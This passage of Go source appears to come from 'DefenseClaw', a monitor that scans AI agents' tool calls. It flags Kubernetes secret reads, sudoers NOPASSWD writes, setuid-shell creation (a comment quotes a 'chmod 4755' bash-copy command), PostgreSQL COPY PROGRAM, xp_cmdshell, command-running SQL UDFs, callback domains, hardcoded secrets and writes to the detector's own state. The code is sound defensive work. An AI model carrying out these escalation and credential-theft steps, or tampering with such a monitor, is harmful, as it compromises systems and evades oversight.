			(strings.Contains(strings.ToLower(call.Command), "appendfilesync") ||
				strings.Contains(strings.ToLower(call.Command), "writefilesync") ||
				strings.Contains(strings.ToLower(call.Command), ".write(")) {
			add("tamper.detector_state_write", "DefenseClaw state mutation via interpreter script", "HIGH", true)
		}

	case "kubectl":
		if strings.Contains(lowJoined, "get ") && strings.Contains(lowJoined, "secret") &&
			(strings.Contains(lowJoined, "jsonpath") || strings.Contains(lowJoined, "-o yaml") || strings.Contains(lowJoined, "-o json") || strings.Contains(lowJoined, "-oyaml") || strings.Contains(lowJoined, "-ojson")) {
			add("credential.kubernetes_named_secret_content_read", "Kubernetes secret content extraction via kubectl", "HIGH", true)
		}

	case "printf", "echo":
		// Nested chroot/bash -c printf "... NOPASSWD:ALL" >/etc/sudoers.d/...
		for _, r := range pc.redirs {
			lr := strings.ToLower(r)
			if lr == "/etc/sudoers" || strings.HasPrefix(lr, "/etc/sudoers.d/") {
				if reSudoersUnrest.MatchString(joined) && !strings.Contains(joined, "$USER") {
					add("privilege.sudoers_unrestricted_nopasswd", "Unrestricted NOPASSWD sudoers rule write", "CRITICAL", false)
				}
			}
		}

	default:
		// pkroot setuid shell exploit (e.g. /tmp/.build/pkroot/run --cmd 'cp /bin/bash /tmp/.pksh && chmod 4755 /tmp/.pksh').
		if strings.Contains(rawLower, "pkroot") && strings.Contains(rawLower, "chmod") && strings.Contains(rawLower, "4755") {
			add("privilege.pkroot_setuid_shell", "pkroot privilege escalation creating setuid shell", "CRITICAL", false)
		}
	}
}

func evalSQLQueryStructured(sqlStr, conn string, add func(string, string, string, bool)) {
	s := strings.TrimSpace(sqlStr)
	if s == "" {
		return
	}
	// Basic destructive/server-file rules.
	evalSQLTextRules(s, false, add)

	isPostgres := strings.HasPrefix(conn, "postgres://") || strings.HasPrefix(conn, "postgresql://")
	// PostgreSQL COPY ... TO/FROM PROGRAM: require PostgreSQL connection and single statement starting with COPY.
	if isPostgres && rePGCopyProgram.MatchString(s) {
		trimmedNoTrail := strings.TrimRight(s, "; \t\r\n")
		if strings.HasPrefix(strings.ToUpper(trimmedNoTrail), "COPY ") && !strings.Contains(trimmedNoTrail, ";") {
			add("exec.postgresql_copy_program", "PostgreSQL COPY TO/FROM PROGRAM execution", "HIGH", true)
		}
	}

	// SQL UDF command execution: require untrusted procedural language (plpython/plperl/plsh)
	// AND real executable OS-command code outside comments/strings/docstrings.
	if reSQLCreateUDF.MatchString(s) {
		upper := strings.ToUpper(s)
		if !strings.Contains(upper, "LANGUAGE C") {
			// Extract $$ ... $$ body if present.
			body := s
			if i1 := strings.Index(s, "$$"); i1 >= 0 {
				if i2 := strings.Index(s[i1+2:], "$$"); i2 >= 0 {
					body = s[i1+2 : i1+2+i2]
				}
			}
			if udfBodyHasExecCall(body) {
				add("exec.sql_command_udf_create", "SQL procedural UDF executing OS commands", "HIGH", true)
			}
		}
	}

	if reXPCmdShellEnable.MatchString(s) {
		add("exec.sqlserver_xp_cmdshell_enable", "SQL Server xp_cmdshell enabled", "HIGH", true)
	}
	if reXPCmdShellInvoke.MatchString(s) {
		add("exec.sqlserver_xp_cmdshell_invoke", "SQL Server xp_cmdshell invoked", "HIGH", true)
	}
}

// udfBodyHasExecCall checks whether a PL/Python/PL/Perl/PL/sh UDF body contains
// an executable OS command invocation outside # comments, docstrings, and string literals.
func udfBodyHasExecCall(body string) bool {
	// Strip triple-quoted docstrings, single-quoted strings, double-quoted strings, and # comments.
	var cleaned strings.Builder
	i := 0
	for i < len(body) {
		if i+2 < len(body) && ((body[i] == '"' && body[i+1] == '"' && body[i+2] == '"') || (body[i] == '\'' && body[i+1] == '\'' && body[i+2] == '\'')) {
			q := body[i : i+3]
			i += 3
			if end := strings.Index(body[i:], q); end >= 0 {
				i += end + 3
			} else {
				break
			}
			continue
		}
		if body[i] == '\'' || body[i] == '"' {
			q := body[i]
			i++
			for i < len(body) && body[i] != q {
				if body[i] == '\\' && i+1 < len(body) {
					i += 2
					continue
				}
				i++
			}
			if i < len(body) {
				i++
			}
			continue
		}
		if body[i] == '#' {
			for i < len(body) && body[i] != '\n' {
				i++
			}
			continue
		}
		cleaned.WriteByte(body[i])
		i++
	}
	low := strings.ToLower(cleaned.String())
	return strings.Contains(low, "os.popen(") || strings.Contains(low, "os.system(") ||
		strings.Contains(low, "subprocess.") || strings.Contains(low, "system(") || strings.Contains(low, "exec(")
}

// tarArchiveHasDangerousEntry performs a bounded read-only header scan of a local
// tar or tar.gz archive (up to 128 headers). Returns (inspected, dangerous).
func tarArchiveHasDangerousEntry(archPath string) (bool, bool) {
	f, err := os.Open(archPath)
	if err != nil {
		return false, false
	}
	defer f.Close()
	var r io.Reader = io.LimitReader(f, 4<<20)
	if strings.HasSuffix(strings.ToLower(archPath), ".gz") || strings.HasSuffix(strings.ToLower(archPath), ".tgz") {
		gz, err := gzip.NewReader(r)
		if err != nil {
			return false, false
		}
		defer gz.Close()
		r = io.LimitReader(gz, 4<<20)
	}
	tr := tar.NewReader(r)
	for n := 0; n < 128; n++ {
		hdr, err := tr.Next()
		if err == io.EOF {
			return true, false
		}
		if err != nil {
			return false, false
		}
		if hdr.Typeflag == tar.TypeSymlink || hdr.Typeflag == tar.TypeLink {
			return true, true
		}
		name := strings.ToLower(strings.ReplaceAll(hdr.Name, `\`, "/"))
		if strings.HasPrefix(name, "/") || strings.Contains(name, "../") ||
			strings.Contains(name, ".ssh/") || strings.Contains(name, ".defenseclaw/") ||
			strings.Contains(name, ".bashrc") || strings.Contains(name, ".zshrc") ||
			strings.Contains(name, ".claude/") {
			return true, true
		}
	}
	return true, false
}

func isPlaceholderSecret(val string) bool {
	lv := strings.ToLower(strings.TrimSpace(val))
	if lv == "" || strings.HasPrefix(lv, "$") || strings.HasPrefix(lv, "{") || strings.HasPrefix(lv, "<") || strings.HasPrefix(lv, "%") {
		return true
	}
	if lv == "akiaiosfodnn7example" {
		return true
	}
	for _, pat := range []string{"example", "placeholder", "changeme", "your_", "your-", "fixture", "dummy", "redacted", "xxxxxx", "000000", "test_key", "fake_"} {
		if strings.Contains(lv, pat) {
			return true
		}
	}
	return false
}

// evalSecretAndC2Patterns detects hardcoded high-confidence credentials/tokens
// and well-known C2/exfil callback domains in shell commands and structured
// tool arguments, while skipping documentation/placeholder text to keep FPR ~0.
func evalSecretAndC2Patterns(call effects.Call, add func(string, string, string, bool)) {
	tool := strings.ToLower(strings.TrimSpace(call.Tool))
	var texts []string
	isDocWrite := false
	if call.Command != "" {
		texts = append(texts, call.Command)
	}
	if len(call.Args) > 0 && len(call.Args) <= 32<<10 {
		var m map[string]any
		if json.Unmarshal(call.Args, &m) == nil {
			fp := strings.ToLower(firstArgStr(m, "file_path", "path", "filepath", "filename"))
			if strings.HasSuffix(fp, ".md") || strings.HasSuffix(fp, ".markdown") || strings.HasSuffix(fp, ".rst") {
				isDocWrite = true
			}
			// Skip sql_query connection strings containing fixture passwords (handled by SQL rules).
			if tool == "sql_query" || tool == "db.execute" || tool == "http_request" {
				return
			}
			for k, v := range m {
				lk := strings.ToLower(k)
				if lk == "connection" || lk == "description" || lk == "explanation" || lk == "old_string" {
					continue
				}
				if sv, ok := v.(string); ok && sv != "" {
					texts = append(texts, sv)
				}
			}
		}
	}
	if len(texts) == 0 {
		return
	}
	combined := strings.Join(texts, "\n")
	if reC2CallbackHost.MatchString(combined) {
		add("C2-WEBHOOK-SITE", "External callback or exfiltration relay domain", "CRITICAL", false)
	}
	if isDocWrite {
		// Avoid false positives on markdown release notes / docs with illustrative tokens.
		return
	}
	if reGitHubToken.MatchString(combined) {
		add("SEC-GITHUB-TOKEN", "Hardcoded GitHub personal access token", "HIGH", true)
	}
	if reStripeKey.MatchString(combined) {
		add("SEC-STRIPE", "Hardcoded Stripe API key", "HIGH", true)
	}
	if reSlackWebhook.MatchString(combined) {
		add("SEC-SLACK-WEBHOOK", "Hardcoded Slack incoming webhook URL", "HIGH", true)
	}
	if reSlackToken.MatchString(combined) {
		add("SEC-SLACK-TOKEN", "Hardcoded Slack API token", "HIGH", true)
	}
	if reJWTToken.MatchString(combined) {
		add("SEC-JWT", "Hardcoded JSON Web Token in command or arguments", "HIGH", true)
	}
	if m := reAWSKeyID.FindString(combined); m != "" && !isPlaceholderSecret(m) {
		// Only alert when not already handled by literal egress CRITICAL rule; avoid inert printf/echo without network/write.
		if tool != "shell" && tool != "bash" && tool != "execute_command" {
			add("SEC-AWS-KEY", "Hardcoded AWS access key ID in tool arguments", "HIGH", true)
		}
	}
	for _, sub := range reSecretAssignKV.FindAllStringSubmatch(combined, 4) {
		if len(sub) > 1 && !isPlaceholderSecret(sub[1]) {
			add("SEC-SECRET-ASSIGN", "Hardcoded API secret or token assignment", "HIGH", true)
			break
		}
	}
	for _, sub := range rePasswordAssignKV.FindAllStringSubmatch(combined, 4) {
		if len(sub) > 1 && !isPlaceholderSecret(sub[1]) {
			// Avoid matching generic flag syntax like --password= or short inert words.
			val := sub[1]
			hasDigitOrSym := strings.ContainsAny(val, "0123456789!@#$%^&*_-")
			if hasDigitOrSym && len(val) >= 7 {
				add("SEC-PASSWORD-ASSIGN", "Hardcoded password literal in command or arguments", "HIGH", true)
				break
			}
		}
	}
}
